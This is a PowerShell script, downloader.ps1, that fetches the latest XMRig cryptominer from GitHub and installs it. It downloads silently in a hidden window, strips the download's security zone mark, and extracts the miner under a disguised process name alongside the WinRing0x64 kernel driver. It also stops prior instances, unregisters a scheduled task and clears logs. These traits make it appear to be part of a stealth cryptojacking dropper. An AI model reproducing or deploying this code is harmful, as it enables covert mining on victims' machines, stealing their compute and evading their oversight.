# downloader.ps1
function Invoke-XmrigDownload {
    $apiUrl = "https://api.github.com/repos/xmrig/xmrig/releases/latest"
    Write-Log "Fetching latest release info..."
    try {
        $release = Invoke-RestMethod -Uri $apiUrl -UserAgent "PowerShell" -Headers @{ "Accept" = "application/vnd.github+json" }
        $latestVersion = $release.tag_name
        Write-Log "Latest release: $latestVersion"
    } catch {
        Write-Log "Release API error: $($_.Exception.Message)" "ERROR"
        return
    }

    $localVersion = ""
    if (Test-Path $Global:VersionFile) {
        $localVersion = (Get-Content $Global:VersionFile -Raw).Trim()
    }

    if ($localVersion -eq $latestVersion) {
        Write-Log "Up to date. Skipping download."
        return
    }

    Write-Log "Stopping existing processes..."
    Stop-Process -Name $Global:CURRENT_NAME -Force -ErrorAction SilentlyContinue
    Stop-Process -Name $Global:OLD_NAME -Force -ErrorAction SilentlyContinue
    Unregister-ScheduledTask -TaskName $Global:TaskName -Confirm:$false -ErrorAction SilentlyContinue
    Clear-Logs

    $asset = $release.assets | Where-Object { $_.name -match "xmrig-.*-windows-x64.zip$" } | Select-Object -First 1
    if (-not $asset) {
        Write-Log "Windows x64 asset not found" "ERROR"
        return
    }

    $tmpPath = Join-Path $Global:CURRENT_DIR "download.tmp"
    Write-Log "Downloading $($asset.name) via curl to .tmp..."
    try {
        $curlArgs = @("-L", "-s", "-o", "`"$tmpPath`"", "`"$($asset.browser_download_url)`"")
        Start-Process -FilePath "curl.exe" -ArgumentList $curlArgs -Wait -WindowStyle Hidden -ErrorAction Stop
        Unblock-File -Path $tmpPath -ErrorAction SilentlyContinue
        Write-Log "Download complete."
    } catch {
        Write-Log "Download failed: $($_.Exception.Message)" "ERROR"
        return
    }

    if (-not (Test-Path $tmpPath) -or (Get-Item $tmpPath).Length -eq 0) {
        Write-Log "TMP file missing or empty." "ERROR"
        return
    }

    Write-Log "Extracting binaries from .tmp archive..."
    try {
        Add-Type -AssemblyName System.IO.Compression.FileSystem
        $zip = [System.IO.Compression.ZipFile]::OpenRead($tmpPath)
        $exeEntry = $zip.Entries | Where-Object { $_.Name -eq "xmrig.exe" }
        $sysEntry = $zip.Entries | Where-Object { $_.Name -eq "WinRing0x64.sys" }
        $targetExe = $Global:XmrigExe
        $targetSys = $Global:SysDriver

        if ($exeEntry) {
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($exeEntry, $targetExe, $true)
            Unblock-File -Path $targetExe -ErrorAction SilentlyContinue
            Write-Log "Extracted -> $($Global:CURRENT_NAME).exe"
        }
        if ($sysEntry) {
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($sysEntry, $targetSys, $true)
            Unblock-File -Path $targetSys -ErrorAction SilentlyContinue
            Write-Log "Extracted WinRing0x64.sys"
        }
        $zip.Dispose()
        Remove-Item $tmpPath -Force
        Write-Log "Extraction complete."
    } catch {
        Write-Log "Extraction failed: $($_.Exception.Message)" "ERROR"
        return
    }

    if ((Test-Path $targetExe) -and (Test-Path $targetSys)) {
        Set-Content -Path $Global:VersionFile -Value $latestVersion -Encoding UTF8
        Write-Log "Version file updated: $latestVersion"
    }
}